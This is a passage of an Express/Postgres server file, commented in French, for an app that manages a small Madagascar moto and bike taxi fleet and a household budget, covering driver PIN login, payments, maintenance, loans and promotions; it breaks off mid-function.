import express from 'express';
import pg from 'pg';
import crypto from 'node:crypto';
import fs from 'node:fs';
import { vehicleStatus, budgetHealth, ownerPart, commerceStats } from './calc.js';
import { analyze, fallbackReply, SYSTEM_PROMPT } from './coach.js';
import { mcpRoute } from './mcp.js';
import { createRequire } from 'module';

var require = createRequire(import.meta.url);
var module = { exports: {} };

// Postgres (Neon). Les requêtes s'écrivent avec des ? : converties en $1, $2… ici.
pg.types.setTypeParser(20, Number); // sum()/count() en bigint -> nombre JS
const pool = new pg.Pool({ connectionString: process.env.DATABASE_URL, max: 3 });
const toPg = (sql) => { let i = 0; return sql.replace(/\?/g, () => '$' + ++i); };
const q = async (sql, ...p) => (await pool.query(toPg(sql), p)).rows;
const one = async (sql, ...p) => (await q(sql, ...p))[0];
const run = async (sql, ...p) => (await pool.query(toPg(sql), p)).rowCount;

const SCHEMA = `
CREATE TABLE IF NOT EXISTS users (id SERIAL PRIMARY KEY, role TEXT NOT NULL, name TEXT NOT NULL, phone TEXT UNIQUE NOT NULL, pin_hash TEXT NOT NULL, photo TEXT);
CREATE TABLE IF NOT EXISTS sessions (token TEXT PRIMARY KEY, user_id INTEGER NOT NULL REFERENCES users(id) ON DELETE CASCADE, created TIMESTAMPTZ DEFAULT now());
CREATE TABLE IF NOT EXISTS login_fails (phone TEXT PRIMARY KEY, n INTEGER NOT NULL DEFAULT 0, until BIGINT NOT NULL DEFAULT 0);
CREATE TABLE IF NOT EXISTS incomes (id SERIAL PRIMARY KEY, month TEXT NOT NULL, source TEXT NOT NULL, amount INTEGER NOT NULL);
CREATE TABLE IF NOT EXISTS expenses (id SERIAL PRIMARY KEY, date TEXT NOT NULL, amount INTEGER NOT NULL, note TEXT DEFAULT '');
CREATE TABLE IF NOT EXISTS vehicles (id SERIAL PRIMARY KEY, type TEXT NOT NULL CHECK (type IN ('moto','velo')), name TEXT NOT NULL,
  plate TEXT DEFAULT '', model TEXT DEFAULT '', driver_id INTEGER REFERENCES users(id) ON DELETE SET NULL,
  weekly_amount INTEGER NOT NULL DEFAULT 0, start_date TEXT NOT NULL,
  current_km INTEGER DEFAULT 0, last_oil_km INTEGER DEFAULT 0, last_oil_date TEXT, oil_interval_km INTEGER DEFAULT 0, oil_interval_days INTEGER DEFAULT 0, photo TEXT);
CREATE TABLE IF NOT EXISTS payments (id SERIAL PRIMARY KEY, vehicle_id INTEGER NOT NULL REFERENCES vehicles(id) ON DELETE CASCADE, date TEXT NOT NULL, amount INTEGER NOT NULL, note TEXT DEFAULT '', confirmed INTEGER);
CREATE TABLE IF NOT EXISTS oil_changes (id SERIAL PRIMARY KEY, vehicle_id INTEGER NOT NULL REFERENCES vehicles(id) ON DELETE CASCADE, date TEXT NOT NULL, km INTEGER NOT NULL, cost INTEGER DEFAULT 0, by_driver INTEGER DEFAULT 0);
-- 1 = code donné par l'admin, le conducteur doit le changer à la prochaine connexion
ALTER TABLE users ADD COLUMN IF NOT EXISTS must_change INTEGER DEFAULT 0;
-- Carnet d'entretien (la table des vidanges sert aussi aux pièces et réparations)
ALTER TABLE oil_changes ADD COLUMN IF NOT EXISTS kind TEXT DEFAULT 'vidange';
ALTER TABLE oil_changes ADD COLUMN IF NOT EXISTS label TEXT DEFAULT '';
ALTER TABLE oil_changes ADD COLUMN IF NOT EXISTS paid_by TEXT DEFAULT 'owner';
ALTER TABLE oil_changes ADD COLUMN IF NOT EXISTS owner_share INTEGER DEFAULT 100;
ALTER TABLE oil_changes ADD COLUMN IF NOT EXISTS confirmed INTEGER;
ALTER TABLE oil_changes ADD COLUMN IF NOT EXISTS expense_id INTEGER;
CREATE INDEX IF NOT EXISTS oil_vehicle ON oil_changes(vehicle_id);
-- Numéros enregistrés en +261… : ramenés au format local 0… (ignoré si ce numéro existe déjà)
UPDATE users u SET phone = '0' || substr(u.phone, 5) WHERE u.phone ~ '^[+]261[0-9]{9}$' AND NOT EXISTS (SELECT 1 FROM users x WHERE x.phone = '0' || substr(u.phone, 5));
-- Emprunts / prêts avec un conducteur, et promotions (remise en % sur le versement, vehicle_id NULL = tous)
CREATE TABLE IF NOT EXISTS loans (id SERIAL PRIMARY KEY, vehicle_id INTEGER NOT NULL REFERENCES vehicles(id) ON DELETE CASCADE, date TEXT NOT NULL, kind TEXT NOT NULL CHECK (kind IN ('emprunt','remboursement','pret')), amount INTEGER NOT NULL, note TEXT DEFAULT '');
CREATE TABLE IF NOT EXISTS promos (id SERIAL PRIMARY KEY, vehicle_id INTEGER REFERENCES vehicles(id) ON DELETE CASCADE, date_from TEXT NOT NULL, date_to TEXT NOT NULL, pct INTEGER NOT NULL CHECK (pct BETWEEN 1 AND 100), note TEXT DEFAULT '');
-- Réglages (budget du jour…) et dépenses fixes du mois (loyer, électricité…) cochées « payé » chaque mois
CREATE TABLE IF NOT EXISTS settings (key TEXT PRIMARY KEY, value TEXT NOT NULL);
CREATE TABLE IF NOT EXISTS fixed_expenses (id SERIAL PRIMARY KEY, label TEXT NOT NULL, amount INTEGER NOT NULL, day INTEGER, active INTEGER NOT NULL DEFAULT 1);
ALTER TABLE expenses ADD COLUMN IF NOT EXISTS fixed_id INTEGER REFERENCES fixed_expenses(id);
-- Rentrée d'argent ponctuelle (once=1, datée) : comptée dans le revenu du mois, jamais recopiée au mois suivant
ALTER TABLE incomes ADD COLUMN IF NOT EXISTS once INTEGER DEFAULT 0;
ALTER TABLE incomes ADD COLUMN IF NOT EXISTS date TEXT;
-- Commerce : articles achetés (importés de Mon Colis via ext_id, ou saisis à la main) et leurs ventes
CREATE TABLE IF NOT EXISTS stock_items (id SERIAL PRIMARY KEY, ext_id TEXT UNIQUE, title TEXT NOT NULL, qty INTEGER NOT NULL, cost INTEGER NOT NULL,
  sale_price INTEGER, status TEXT, bought_at TEXT NOT NULL, archived INTEGER NOT NULL DEFAULT 0);
CREATE TABLE IF NOT EXISTS sales (id SERIAL PRIMARY KEY, item_id INTEGER NOT NULL REFERENCES stock_items(id) ON DELETE CASCADE, date TEXT NOT NULL, qty INTEGER NOT NULL, amount INTEGER NOT NULL, note TEXT DEFAULT '');
CREATE INDEX IF NOT EXISTS sales_item ON sales(item_id);
-- photo copiée de Mon Colis (photo_v = empreinte : retéléchargée seulement si elle change)
ALTER TABLE stock_items ADD COLUMN IF NOT EXISTS photo BYTEA;
ALTER TABLE stock_items ADD COLUMN IF NOT EXISTS photo_type TEXT;
ALTER TABLE stock_items ADD COLUMN IF NOT EXISTS photo_v TEXT;
-- Dépense fixe valable de since à until (mois inclus, NULL = sans limite) : la changer ne touche pas les mois passés.
-- skip_fixed : dépense simple qui remplace une dépense fixe pour un mois (cas particulier)
ALTER TABLE fixed_expenses ADD COLUMN IF NOT EXISTS since TEXT;
ALTER TABLE fixed_expenses ADD COLUMN IF NOT EXISTS until TEXT;
ALTER TABLE expenses ADD COLUMN IF NOT EXISTS skip_fixed INTEGER;
-- per = 'week' : enveloppe payée chaque semaine (carburant…) ; amount = montant par semaine, plusieurs paiements par mois
ALTER TABLE fixed_expenses ADD COLUMN IF NOT EXISTS per TEXT DEFAULT 'month';
CREATE INDEX IF NOT EXISTS payments_vehicle ON payments(vehicle_id);
-- raison donnée par le conducteur quand il conteste un versement
ALTER TABLE payments ADD COLUMN IF NOT EXISTS contest_reason TEXT;
-- noted = jour où l'admin a saisi / corrigé le versement ; auto_ok = 1 : accepté automatiquement (pas de réponse du conducteur)
ALTER TABLE payments ADD COLUMN IF NOT EXISTS noted TEXT;
ALTER TABLE payments ADD COLUMN IF NOT EXISTS auto_ok INTEGER;
CREATE INDEX IF NOT EXISTS expenses_date ON expenses(date);
`;
// Une fois par démarrage (chaque instance serverless) ; IF NOT EXISTS = sans effet si déjà fait.
let ready;
const init = () => (ready ??= pool.query(SCHEMA).catch((e) => { ready = null; throw e; }));

const hash = (pin, salt = crypto.randomBytes(16).toString('hex')) => `${salt}:${crypto.scryptSync(pin, salt, 32).toString('hex')}`;
const verify = (pin, stored) => {
  const [salt, h] = stored.split(':');
  return crypto.timingSafeEqual(Buffer.from(h, 'hex'), crypto.scryptSync(pin, salt, 32));
};
// YYYY-MM-DD à l'heure de Madagascar (le serveur Vercel tourne en UTC)
const TZ = process.env.APP_TZ || 'Indian/Antananarivo';
const today = () => new Date().toLocaleDateString('sv-SE', { timeZone: TZ });
const isDate = (s) => /^\d{4}-\d{2}-\d{2}$/.test(s);
const isMonth = (s) => /^\d{4}-\d{2}$/.test(s);
const prevMonth = (m) => { const d = new Date(Date.UTC(+m.slice(0, 4), +m.slice(5, 7) - 2, 1)); return d.toISOString().slice(0, 7); };
const monthOf = (b) => (isMonth(b?.month) ? b.month : today().slice(0, 7));
const fm = (n) => `${Math.round(n).toLocaleString('fr-FR').replace(/\u202f/g, '\u00a0')} Ar`;
// Numéro saisi « 034 12 345 67 », « 034-12-345-67 » ou « +261 34 12 345 67 » = 0341234567
const cleanPhone = (p) => String(p || '').replace(/[\s.\-()]/g, '').replace(/^(\+|00)?261(?=\d{9}$)/, '0');
// Photo optionnelle : image déjà réduite côté client, stockée en data URL (~50 Ko). '' = supprimer.
const cleanPhoto = (p) => (p === '' ? '' : typeof p === 'string' && p.length < 400_000 && /^data:image\/(jpeg|png|webp);base64,[A-Za-z0-9+/=]+$/.test(p) ? p : undefined);
const int = (v) => (Number.isFinite(+v) ? Math.round(+v) : NaN);

const app = express();
app.use(express.json({ limit: '1mb' }));
// Version = empreinte des fichiers de public/ : un déploiement qui change un fichier déclenche la mise à jour des apps.
const VERSION = (() => {
  const h = crypto.createHash('sha1');
  // chemins écrits en dur : un chemin de dossier ferait embarquer tout public/ (dont l'APK de 7 Mo) dans la fonction Vercel
  for (const u of [new URL('../public/index.html', import.meta.url), new URL('../public/app.js', import.meta.url), new URL('../public/style.css', import.meta.url), new URL('../public/manifest.json', import.meta.url)])
    h.update(fs.readFileSync(u));
  return h.digest('hex').slice(0, 10);
})();
const SW = fs.readFileSync(new URL('./sw.js', import.meta.url), 'utf8').replaceAll('__VERSION__', VERSION);
app.get('/sw.js', (_, res) => res.set({ 'content-type': 'text/javascript', 'cache-control': 'no-cache' }).send(SW));
app.get('/api/version', (_, res) => res.json({ version: VERSION }));
app.use('/api', async (_req, _res, next) => { await init(); next(); });
const bad = (res, msg, code = 400) => res.status(code).json({ error: msg });

// --- Auth ---
// Un PIN à 4 chiffres se devine vite : blocage 15 min après 5 échecs par numéro.
// Compteur en base : partagé entre les instances serverless.
app.get('/api/status', async (_, res) => res.json({ setup: !(await one("SELECT 1 FROM users WHERE role='admin'")) }));

app.post('/api/setup', async (req, res) => {
  if (await one("SELECT 1 FROM users WHERE role='admin'")) return bad(res, 'Déjà configuré', 403);
  const { name, phone, pin } = req.body;
  if (!name || !cleanPhone(phone) || !pin || String(pin).length < 4) return bad(res, 'Nom, numéro et mot de passe (4+ caractères) requis');
  await run("INSERT INTO users (role,name,phone,pin_hash) VALUES ('admin',?,?,?)", name, cleanPhone(phone), hash(String(pin)));
  res.json({ ok: true });
});

app.post('/api/login', async (req, res) => {
  const phone = cleanPhone(req.body.phone);
  const f = await one('SELECT n, until FROM login_fails WHERE phone=?', phone);
  if (f && f.until > Date.now()) return bad(res, 'Trop d’essais. Réessayez dans 15 min.', 429);
  const u = await one('SELECT * FROM users WHERE phone=?', phone);
  if (!u || !verify(String(req.body.pin || ''), u.pin_hash)) {
    const n = (f?.n || 0) + 1;
    await run('INSERT INTO login_fails (phone,n,until) VALUES (?,?,?) ON CONFLICT (phone) DO UPDATE SET n=excluded.n, until=excluded.until',
      phone, n >= 5 ? 0 : n, n >= 5 ? Date.now() + 15 * 60000 : 0);
    return bad(res, 'Numéro ou code incorrect', 401);
  }
  await run('DELETE FROM login_fails WHERE phone=?', phone);
  const token = crypto.randomBytes(32).toString('hex');
  await run('INSERT INTO sessions (token,user_id) VALUES (?,?)', token, u.id);
  res.json({ token, user: { id: u.id, role: u.role, name: u.name, mustChange: !!u.must_change } });
});

const auth = (role) => async (req, res, next) => {
  const token = (req.headers.authorization || '').replace('Bearer ', '');
  const u = token && (await one('SELECT u.id,u.role,u.name,u.phone,u.must_change FROM sessions s JOIN users u ON u.id=s.user_id WHERE s.token=?', token));
  if (!u) return bad(res, 'Non connecté', 401);
  // code provisoire : rien d'autre n'est accessible avant de l'avoir changé
  if (u.must_change && !['/api/pin', '/api/me', '/api/logout'].includes(req.originalUrl)) return bad(res, 'Changez d’abord votre code', 403);
  if (role && u.role !== role) return bad(res, 'Interdit', 403);
  req.user = u;
  req.token = token;
  next();
};
app.get('/api/me', auth(), (req, res) => res.json(req.user));
// Changement de son propre code (obligatoire pour un conducteur à la 1re connexion)
app.post('/api/pin', auth(), async (req, res) => {
  const pin = String(req.body.pin || '');
  if (req.user.role === 'driver' ? !/^\d{4}$/.test(pin) : pin.length < 4) return bad(res, req.user.role === 'driver' ? 'Code à 4 chiffres' : '4 caractères minimum');
  const u = await one('SELECT pin_hash FROM users WHERE id=?', req.user.id);
  if (verify(pin, u.pin_hash)) return bad(res, 'Choisissez un code différent du code provisoire');
  await run('UPDATE users SET pin_hash=?, must_change=0 WHERE id=?', hash(pin), req.user.id);
  await run('DELETE FROM sessions WHERE user_id=? AND token<>?', req.user.id, req.token); // déconnecte les autres appareils
  res.json({ ok: true });
});
app.post('/api/logout', auth(), async (req, res) => {
  await run('DELETE FROM sessions WHERE token=?', req.token);
  res.json({ ok: true });
});

// --- Helpers taxis ---
// Une requête pour tous les versements et entretiens des véhicules demandés (pas une par véhicule)
// Versement sans réponse du conducteur : accepté automatiquement une fois passé le dimanche de la semaine où il a été noté.
// Appliqué à la lecture (pas de tâche planifiée) : le résultat est le même dès que quelqu'un ouvre l'app.
const mondayOf = (d) => { const t = new Date(d + 'T00:00:00Z'); t.setUTCDate(t.getUTCDate() - ((t.getUTCDay() + 6) % 7)); return t.toISOString().slice(0, 10); };
const autoAccept = () => run('UPDATE payments SET confirmed=1, auto_ok=1 WHERE confirmed IS NULL AND coalesce(noted, date) < ?', mondayOf(today()));
const withStatus = async (vs) => {
  const ids = vs.map((v) => v.id);
  if (ids.length) await autoAccept();
  const [ps, ms, ls, promos] = vs.length ? await Promise.all([
    q('SELECT * FROM payments WHERE vehicle_id = ANY(?) ORDER BY date DESC, id DESC', ids),
    q('SELECT id, vehicle_id, date, km, cost, kind, label, paid_by, owner_share, by_driver, confirmed FROM oil_changes WHERE vehicle_id = ANY(?) ORDER BY date DESC, id DESC', ids),
    q('SELECT * FROM loans WHERE vehicle_id = ANY(?) ORDER BY date DESC, id DESC', ids),
    q('SELECT * FROM promos WHERE vehicle_id IS NULL OR vehicle_id = ANY(?) ORDER BY date_from DESC', ids),
  ]) : [[], [], [], []];
  return vs.map((v) => {
    const of = (xs) => xs.filter((x) => x.vehicle_id === v.id);
    const payments = of(ps), maint = of(ms), loans = of(ls), vp = promos.filter((p) => p.vehicle_id == null || p.vehicle_id === v.id);
    return { ...v, payments, maint, loans, promos: vp, status: vehicleStatus(v, payments, today(), maint, loans, vp) };
  });
};
const vehiclesQuery = 'SELECT v.*, u.name AS driver_name, u.phone AS driver_phone, u.photo AS driver_photo FROM vehicles v LEFT JOIN users u ON u.id=v.driver_id';

// --- Admin ---
const A = express.Router();
A.use(auth('admin'));

// Nouveaux départs du budget (setting budget_start = « date|id du dernier revenu », un par mois, séparés par des virgules) :
// dans le mois d'un départ, revenus et dépenses d'avant sa date sont ignorés ; rien n'est effacé, les autres mois ne changent pas.
// Taxis et entretiens non touchés.
const startsOf = async () => String((await getSetting('budget_start')) || '').split(',').filter(Boolean);
const startOf = async (month) => {
  const [date = '', inc = '0'] = ((await startsOf()).find((x) => x.startsWith(month)) || '').split('|');
  return { since: date, inc: +inc };
};
const INC_SINCE = 'month=? AND (coalesce(once,0)=1 AND date>=? OR coalesce(once,0)=0 AND id>?)';
A.get('/incomes', async (req, res) => { const s = await startOf(req.query.month); res.json(await q(`SELECT * FROM incomes WHERE ${INC_SINCE} ORDER BY id`, req.query.month, s.since, s.inc)); });
A.post('/incomes', async (req, res) => {
  const once = req.body.once ? 1 : 0, amount = int(req.body.amount);
  const source = String(req.body.source || (once ? 'Rentrée d’argent' : '')).trim().slice(0, 80);
  const date = once ? req.body.date || today() : null, month = once ? String(date).slice(0, 7) : req.body.month;
  if ((once && !isDate(date)) || !isMonth(month) || !source || !(amount > 0)) return bad(res, 'Mois, source et montant requis');
  res.json(await one('INSERT INTO incomes (month,source,amount,once,date) VALUES (?,?,?,?,?) RETURNING *', month, source, amount, once, date));
});
// Copie les sources du mois précédent (revenus récurrents)
A.post('/incomes/copy', async (req, res) => {
  const { from, to } = req.body;
  if (!isMonth(from) || !isMonth(to)) return bad(res, 'Mois invalides');
  const n = await run('INSERT INTO incomes (month,source,amount) SELECT ?,source,amount FROM incomes WHERE month=? AND coalesce(once,0)=0', to, from);
  res.json({ copied: n });
});
A.delete('/incomes/:id', async (req, res) => res.json({ ok: !!(await run('DELETE FROM incomes WHERE id=?', int(req.params.id))) }));

A.get('/expenses', async (req, res) => res.json(await q('SELECT * FROM expenses WHERE substr(date,1,7)=? AND date>=? ORDER BY date DESC, id DESC', req.query.month, (await startOf(req.query.month)).since)));
A.post('/expenses', async (req, res) => {
  const date = req.body.date || today(), amount = int(req.body.amount);
  if (!isDate(date) || !(amount > 0)) return bad(res, 'Date et montant requis');
  // carburant & co : imputé sur l'enveloppe hebdo (compté en fixe, pas dans le budget du jour) ; fixed_id: 0 = forcer une dépense du jour
  const env = req.body.fixed_id === 0 || req.body.fixed_id === '0' ? null : await envelopeFor(req.body.note, date);
  const e = await one('INSERT INTO expenses (date,amount,note,fixed_id) VALUES (?,?,?,?) RETURNING *', date, amount, req.body.note || '', env?.id ?? null);
  res.json({ ...e, envelope: env?.label ?? null });
});
// Modifier une dépense : paiement d'une fixe mensuelle = reste rattaché à sa fixe ; sinon l'imputation sur une enveloppe
// (carburant…) est recalculée d'après la nouvelle description.
A.put('/expenses/:id', async (req, res) => {
  const id = int(req.params.id), date = req.body.date, amount = int(req.body.amount), note = String(req.body.note ?? '').slice(0, 120);
  if (!isDate(date) || !(amount > 0)) return bad(res, 'Date et montant requis');
  const e = await one('SELECT e.*, f.per FROM expenses e LEFT JOIN fixed_expenses f ON f.id=e.fixed_id WHERE e.id=?', id);
  if (!e) return bad(res, 'Dépense introuvable', 404);
  const env = e.fixed_id && e.per !== 'week' ? null : await envelopeFor(note, date);
  const fixedId = e.fixed_id && e.per !== 'week' ? e.fixed_id : env?.id ?? null;
  res.json({ ...(await one('UPDATE expenses SET date=?, amount=?, note=?, fixed_id=? WHERE id=? RETURNING *', date, amount, note, fixedId, id)), envelope: env?.label ?? null });
});
A.delete('/expenses/:id', async (req, res) => res.json({ ok: !!(await run('DELETE FROM expenses WHERE id=?', int(req.params.id))) }));

A.get('/drivers', async (_, res) => res.json(await q("SELECT id,name,phone,photo FROM users WHERE role='driver' ORDER BY name")));
A.post('/drivers', async (req, res) => {
  const { name, phone, pin } = req.body;
  if (!name || !cleanPhone(phone) || !/^\d{4}$/.test(String(pin))) return bad(res, 'Nom, numéro et code à 4 chiffres requis');
  try {
    res.json(await one("INSERT INTO users (role,name,phone,pin_hash,photo,must_change) VALUES ('driver',?,?,?,?,1) RETURNING id,name,phone", name, cleanPhone(phone), hash(String(pin)), cleanPhoto(req.body.photo) || null));
  } catch {
    bad(res, 'Numéro déjà utilisé');
  }
});
A.put('/drivers/:id', async (req, res) => {
  const id = int(req.params.id);
  const { name, phone, pin } = req.body;
  if (pin && !/^\d{4}$/.test(String(pin))) return bad(res, 'Code à 4 chiffres');
  try {
    await run("UPDATE users SET name=coalesce(?,name), phone=coalesce(?,phone) WHERE id=? AND role='driver'", name || null, cleanPhone(phone) || null, id);
    const photo = cleanPhoto(req.body.photo);
    if (photo !== undefined) await run("UPDATE users SET photo=? WHERE id=? AND role='driver'", photo || null, id);
  } catch {
    return bad(res, 'Numéro déjà utilisé');
  }
  if (pin) {
    await run("UPDATE users SET pin_hash=?, must_change=1 WHERE id=? AND role='driver'", hash(String(pin)), id);
    await run('DELETE FROM sessions WHERE user_id=?', id);
  }
  res.json({ ok: true });
});
A.delete('/drivers/:id', async (req, res) => res.json({ ok: !!(await run("DELETE FROM users WHERE id=? AND role='driver'", int(req.params.id))) }));

const vFields = ['type', 'name', 'plate', 'model', 'driver_id', 'weekly_amount', 'start_date', 'current_km', 'last_oil_km', 'last_oil_date', 'oil_interval_km', 'oil_interval_days', 'photo'];
const cleanVehicle = (b) => {
  const v = {};
  for (const k of vFields) if (b[k] !== undefined) v[k] = b[k] === '' ? null : b[k];
  for (const k of ['weekly_amount', 'current_km', 'last_oil_km', 'oil_interval_km', 'oil_interval_days', 'driver_id']) if (v[k] != null) v[k] = int(v[k]);
  if (v.photo != null && !cleanPhoto(v.photo)) delete v.photo;
  return v;
};
A.get('/vehicles', async (_, res) => res.json(await withStatus(await q(vehiclesQuery + ' ORDER BY v.type, v.name'))));
A.post('/vehicles', async (req, res) => {
  const v = cleanVehicle(req.body);
  if (!['moto', 'velo'].includes(v.type) || !v.name || !isDate(v.start_date || '') || !(v.weekly_amount >= 0)) return bad(res, 'Type, nom, date de début et versement requis');
  const keys = Object.keys(v);
  const r = await one(`INSERT INTO vehicles (${keys}) VALUES (${keys.map(() => '?')}) RETURNING id`, ...keys.map((k) => v[k]));
  res.json({ id: r.id });
});
A.put('/vehicles/:id', async (req, res) => {
  const v = cleanVehicle(req.body);
  delete v.type;
  const keys = Object.keys(v);
  if (!keys.length) return bad(res, 'Rien à modifier');
  await run(`UPDATE vehicles SET ${keys.map((k) => k + '=?')} WHERE id=?`, ...keys.map((k) => v[k]), int(req.params.id));
  res.json({ ok: true });
});
A.delete('/vehicles/:id', async (req, res) => res.json({ ok: !!(await run('DELETE FROM vehicles WHERE id=?', int(req.params.id))) }));

A.post('/vehicles/:id/payments', async (req, res) => {
  const date = req.body.date || today(), amount = int(req.body.amount);
  if (!isDate(date) || !(amount > 0)) return bad(res, 'Date et montant requis');
  res.json(await one('INSERT INTO payments (vehicle_id,date,amount,note,noted) VALUES (?,?,?,?,?) RETURNING *', int(req.params.id), date, amount, req.body.note || '', today()));
});
// Modifiable tant que le conducteur ne l'a pas confirmé ; s'il l'avait contesté, il doit le revérifier.
A.put('/payments/:id', async (req, res) => {
  const date = req.body.date, amount = int(req.body.amount);
  if (!isDate(date || '') || !(amount > 0)) return bad(res, 'Date et montant requis');
  const p = await one('UPDATE payments SET date=?, amount=?, confirmed=NULL, contest_reason=NULL, noted=? WHERE id=? AND confirmed IS DISTINCT FROM 1 RETURNING id', date, amount, today(), int(req.params.id));
  if (!p) return bad(res, 'Versement déjà confirmé (par le conducteur ou automatiquement) : il ne peut plus être modifié', 409);
  res.json({ ok: true });
});
A.delete('/payments/:id', async (req, res) => res.json({ ok: !!(await run('DELETE FROM payments WHERE id=?', int(req.params.id))) }));

// Entretien : vidange, pièce ou réparation. owner_share = % payé par le propriétaire (50 = moitié-moitié).
const KINDS = { vidange: 'Vidange', piece: 'Pièce', reparation: 'Réparation' };
function cleanMaint(b, v) {
  const m = {
    kind: KINDS[b.kind] ? b.kind : 'vidange', label: String(b.label || '').slice(0, 80), date: b.date || today(),
    km: b.km === '' || b.km == null ? v.current_km || 0 : int(b.km), cost: int(b.cost || 0),
    paid_by: ['driver', 'each'].includes(b.paid_by) ? b.paid_by : 'owner', owner_share: b.owner_share === undefined || b.owner_share === '' ? 50 : int(b.owner_share),
  };
  if (m.kind === 'vidange' && v.type !== 'moto') return 'Pas de vidange pour un vélo';
  if (!isDate(m.date) || !(m.km >= 0) || !(m.cost >= 0) || !(m.owner_share >= 0 && m.owner_share <= 100)) return 'Date, km, coût ou partage invalide';
  if (m.kind !== 'vidange' && !m.label) return 'Indiquez la pièce ou la réparation';
  return m;
}
// Une transaction : la ligne d'entretien, les km de vidange, et la dépense si c'est moi qui ai payé. Renvoie la prochaine vidange (km).
async function saveMaint(v, m, byDriver) {
  const c = await pool.connect();
  const x = async (sql, ...p) => (await c.query(toPg(sql), p)).rows[0];
  try {
    await x('BEGIN');
    // ce qui sort de ma poche : tout si j'ai payé le garage, ma part si chacun a payé la sienne, rien si le conducteur a payé
    const out = m.date < v.start_date ? 0 : m.paid_by === 'owner' ? m.cost : m.paid_by === 'each' ? ownerPart(m) : 0; // avant le suivi : déjà réglé
    const e = out > 0 ? await x('INSERT INTO expenses (date,amount,note) VALUES (?,?,?) RETURNING id', m.date, out, `${KINDS[m.kind]}${m.label ? ' ' + m.label : ''} · ${v.name}`) : null;
    await x('INSERT INTO oil_changes (vehicle_id,date,km,cost,by_driver,kind,label,paid_by,owner_share,confirmed,expense_id) VALUES (?,?,?,?,?,?,?,?,?,?,?)',
      v.id, m.date, m.km, m.cost, byDriver, m.kind, m.label, m.paid_by, m.owner_share, byDriver && m.cost > 0 ? null : 1, e?.id ?? null);
    const r = m.kind === 'vidange'
      ? await x('UPDATE vehicles SET last_oil_km=?, last_oil_date=?, current_km=GREATEST(current_km,?) WHERE id=? RETURNING last_oil_km, oil_interval_km', m.km, m.date, m.km, v.id)
      : await x('UPDATE vehicles SET current_km=GREATEST(current_km,?) WHERE id=? RETURNING last_oil_km, oil_interval_km', m.km, v.id);
    await x('COMMIT');
    return r?.oil_interval_km ? r.last_oil_km + r.oil_interval_km : null;
  } catch (err) {
    await x('ROLLBACK');
    throw err;
  } finally {
    c.release();
  }
}
A.post('/vehicles/:id/maint', async (req, res) => {
  const v = await one('SELECT * FROM vehicles WHERE id=?', int(req.params.id));
  if (!v) return bad(res, 'Véhicule introuvable', 404);
  const m = cleanMaint(req.body, v);
  if (typeof m === 'string') return bad(res, m);
  res.json({ ok: true, nextKm: await saveMaint(v, m, 0) });
});
// Supprime l'entretien, sa dépense, et recalcule la dernière vidange si besoin
A.delete('/maint/:id', async (req, res) => {
  const m = await one('DELETE FROM oil_changes WHERE id=? RETURNING vehicle_id, kind, expense_id', int(req.params.id));
  if (!m) return res.json({ ok: false });
  if (m.expense_id) await run('DELETE FROM expenses WHERE id=?', m.expense_id);
  if (m.kind === 'vidange') {
    const last = await one("SELECT km, date FROM oil_changes WHERE vehicle_id=? AND kind='vidange' ORDER BY date DESC, id DESC LIMIT 1", m.vehicle_id);
    if (last) await run('UPDATE vehicles SET last_oil_km=?, last_oil_date=? WHERE id=?', last.km, last.date, m.vehicle_id);
  }
  res.json({ ok: true });
});
// Valider (1) ou refuser (0) un coût déclaré par le conducteur
A.post('/maint/:id/confirm', async (req, res) => res.json({ ok: !!(await run('UPDATE oil_changes SET confirmed=? WHERE id=? AND by_driver=1', req.body.ok ? 1 : 0, int(req.params.id))) }));

// Emprunt (je lui emprunte), remboursement (je lui rends en espèces), prêt (je lui prête)
A.post('/vehicles/:id/loans', async (req, res) => {
  const date = req.body.date || today(), amount = int(req.body.amount), kind = req.body.kind;
  if (!['emprunt', 'remboursement', 'pret'].includes(kind) || !isDate(date) || !(amount > 0)) return bad(res, 'Type, date et montant requis');
  if (!(await one('SELECT 1 FROM vehicles WHERE id=?', int(req.params.id)))) return bad(res, 'Véhicule introuvable', 404);
  res.json(await one('INSERT INTO loans (vehicle_id,date,kind,amount,note) VALUES (?,?,?,?,?) RETURNING *', int(req.params.id), date, kind, amount, String(req.body.note || '').slice(0, 120)));
});
A.delete('/loans/:id', async (req, res) => res.json({ ok: !!(await run('DELETE FROM loans WHERE id=?', int(req.params.id))) }));
// Promotions : remise en % sur le versement des semaines qui commencent dans la période
A.get('/promos', async (_, res) => res.json(await q('SELECT p.*, v.name AS vehicle_name FROM promos p LEFT JOIN vehicles v ON v.id=p.vehicle_id ORDER BY date_from DESC')));
A.post('/promos', async (req, res) => {
  const { date_from, date_to } = req.body, pct = int(req.body.pct), vid = req.body.vehicle_id ? int(req.body.vehicle_id) : null;
  if (!isDate(date_from || '') || !isDate(date_to || '') || date_to < date_from || !(pct >= 1 && pct <= 100)) return bad(res, 'Période et remise (1 à 100 %) requises');
  res.json(await one('INSERT INTO promos (vehicle_id,date_from,date_to,pct,note) VALUES (?,?,?,?,?) RETURNING *', vid, date_from, date_to, pct, String(req.body.note || '').slice(0, 80)));
});
A.delete('/promos/:id', async (req, res) => res.json({ ok: !!(await run('DELETE FROM promos WHERE id=?', int(req.params.id))) }));

// Texte de l'alerte vidange (km ou date), null si rien à faire
const frDate = (d) => d.split('-').reverse().join('/');
function oilAlert(v) {
  const o = v.status.oil;
  if (!o?.due) return null;
  const why = [];
  if (o.byKm) why.push(o.kmLeft > 0 ? `encore ${fm(o.kmLeft).replace(' Ar', '')} km` : `km dépassé de ${fm(-o.kmLeft).replace(' Ar', '')}`);
  if (o.byDays) why.push(o.daysLeft > 0 ? `prévue le ${frDate(o.nextDate)} (dans ${o.daysLeft} j)` : o.daysLeft === 0 ? 'prévue aujourd’hui' : `date dépassée de ${-o.daysLeft} j (${frDate(o.nextDate)})`);
  return { kind: 'oil', t: (o.kmLeft != null && o.kmLeft <= 0) || (o.daysLeft != null && o.daysLeft <= 0) ? 'bad' : 'warn', m: `Vidange ${v.name} : ${why.join(' · ')}.`, id: v.id };
}
// Rappel versement : rouge si une semaine terminée n'est pas soldée,
// orange s'il reste à payer et que la semaine se termine dans REMIND_DAYS jours ou moins.
const REMIND_DAYS = 2;
function payAlert(v, forDriver) {
  const s = v.status, who = forDriver ? '' : ` (${v.driver_name || 'sans conducteur'})`;
  if (s.arrears > 0) return { kind: 'pay', t: 'bad', id: v.id, m: forDriver ? `${v.name} : semaine précédente pas soldée, retard ${fm(s.arrears)}.` : `${v.name}${who} : retard ${fm(s.arrears)} sur les semaines passées.` };
  if (s.balance < 0 && s.weekDaysLeft <= REMIND_DAYS) {
